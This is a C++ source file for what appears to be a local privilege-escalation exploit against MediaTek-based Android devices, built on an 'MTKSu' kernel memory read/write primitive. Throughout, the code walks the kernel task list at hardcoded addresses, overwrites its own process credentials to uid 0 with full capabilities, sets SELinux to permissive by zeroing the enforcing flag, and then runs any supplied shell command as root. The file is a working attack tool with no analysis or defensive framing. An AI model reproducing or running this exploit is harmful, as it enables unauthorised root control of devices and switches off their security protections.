// 提权后在进程内直接执行 shell 命令, 输出通过预开 fd 写入文件
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cerrno>
#include <unistd.h>
#include <fcntl.h>
#include <memory>
#include <vector>
#include <sys/syscall.h>
#include <sys/wait.h>
#include "mtk_su.hpp"

static uint64_t rd64v(std::vector<uint8_t>& b, size_t o) { uint64_t v=0; if(o+8<=b.size()) memcpy(&v,&b[o],8); return v; }
static uint32_t rd32v(std::vector<uint8_t>& b, size_t o) { uint32_t v=0; if(o+4<=b.size()) memcpy(&v,&b[o],4); return v; }
static bool iskptr(uint64_t v) { return v >= 0xffffff8000000000ULL; }
static uint64_t va_to_phys(uint64_t va) {
    if (va >= 0xffffffc000000000ULL) return va - 0xffffffc000000000ULL + 0x40000000ULL;
    return va - 0xffffff8008080000ULL + 0x40080000ULL;
}

int main(int argc, char** argv) {
    // PRE-OPEN: output file + pipe to feed command to child
    const char *outfile = "/data/local/tmp/.rc_out";
    int ofd = open(outfile, O_WRONLY | O_CREAT | O_TRUNC, 0666);

    int mypid = getpid();
    uint32_t myuid = (uint32_t)getuid();
    char mycomm[17] = {0};
    FILE *fp = fopen("/proc/self/comm", "r");
    if (fp) { fgets(mycomm, sizeof(mycomm), fp); fclose(fp); for (char*p=mycomm;*p;p++) if(*p=='\n')*p=0; }

    auto rw = std::make_unique<MTKSu>();
    if (!rw->initialize()) return 1;
    auto ib = std::make_unique<std::vector<uint8_t>>();
    if (!rw->read(0xffffff800936ed30ULL, 0x800, ib)) return 1;

    size_t comm_off = 0;
    for (size_t o = 0; o+8 <= ib->size(); o += 8)
        if (memcmp(&(*ib)[o], "swapper/", 8) == 0) { comm_off = o; break; }

    uint64_t head = rd64v(*ib, 0x368), cur = head;
    size_t clen = strlen(mycomm);
    bool done = false;

    for (int i = 0; i < 1200 && iskptr(cur) && !done; i++) {
        uint64_t task = cur - 0x368;
        auto pb = std::make_unique<std::vector<uint8_t>>();
        if (!rw->read_phys_public(va_to_phys(task), 0x800, pb)) break;
        if (memcmp(&(*pb)[comm_off], mycomm, clen) != 0 || (*pb)[comm_off+clen] != 0) {
            uint64_t n=rd64v(*pb,0x368); if(n==head)break; cur=n; continue;
        }
        bool pidok = false;
        for (size_t o = 0x300; o+4 <= 0x500; o += 4)
            if (rd32v(*pb, o) == (uint32_t)mypid) { pidok = true; break; }
        if (!pidok) { uint64_t n=rd64v(*pb,0x368); if(n==head)break; cur=n; continue; }

        for (size_t o = 0x300; o+8 <= comm_off; o += 8) {
            uint64_t a = rd64v(*pb, o);
            if (!iskptr(a)) continue;
            auto c = std::make_unique<std::vector<uint8_t>>();
            if (!rw->read_phys_public(va_to_phys(a), 0x48, c)) continue;
            uint32_t u = rd32v(*c, 0);
            if (u==0 || u>=0x10000) continue;
            bool all = true;
            for (int k=0;k<8;k++) if (rd32v(*c,4+k*4)!=myuid) { all=false; break; }
            if (!all) continue;
            uint64_t cp = va_to_phys(a);
            std::vector<uint8_t> z(32,0); auto zp=std::make_unique<std::vector<uint8_t>>(z);
            rw->write_phys_public(cp + 4, zp);
            std::vector<uint8_t> sb(8,0); auto sbp=std::make_unique<std::vector<uint8_t>>(sb);
            rw->write_phys_public(cp + 0x24, sbp);
            uint64_t ones=~0ULL; std::vector<uint8_t> cs(8); memcpy(cs.data(),&ones,8);
            for (uint64_t off : {0x28ULL,0x30ULL,0x38ULL,0x40ULL}) {
                auto v=std::make_unique<std::vector<uint8_t>>(cs);
                rw->write_phys_public(cp + off, v);
            }
            done = true;
        }
    }
    if (!done) { if(ofd>=0){dprintf(ofd,"[!] cred patch failed\n");close(ofd);} return 1; }

    // selinux permissive
    std::vector<uint8_t> zb(4,0); auto zp = std::make_unique<std::vector<uint8_t>>(zb);
    rw->write_phys_public(va_to_phys(0xffffff800967867cULL), zp);
    rw->cleanup();

    long uid = syscall(174);
    if (ofd >= 0) dprintf(ofd, "[root] uid=%ld euid=%ld\n", uid, (long)syscall(175));

    if (uid != 0) { if(ofd>=0){dprintf(ofd,"[!] not root\n");close(ofd);} return 1; }

    if (argc > 1) {
        // run the requested command as root, output to the pre-opened fd
        pid_t pid = fork();
        if (pid == 0) {
            if (ofd >= 0) { dup2(ofd, 1); dup2(ofd, 2); }
            char *a[] = { (char*)"/system/bin/sh", (char*)"-c", argv[1], NULL };
            execv(a[0], a);
            _exit(127);
        }
        int st=0; waitpid(pid,&st,0);
        if (ofd >= 0) { dprintf(ofd, "[exit %d]\n", st); fsync(ofd); close(ofd); }
    } else {
        if (ofd >= 0) { dprintf(ofd, "[root] ready\n"); fsync(ofd); close(ofd); }
    }
    return 0;
}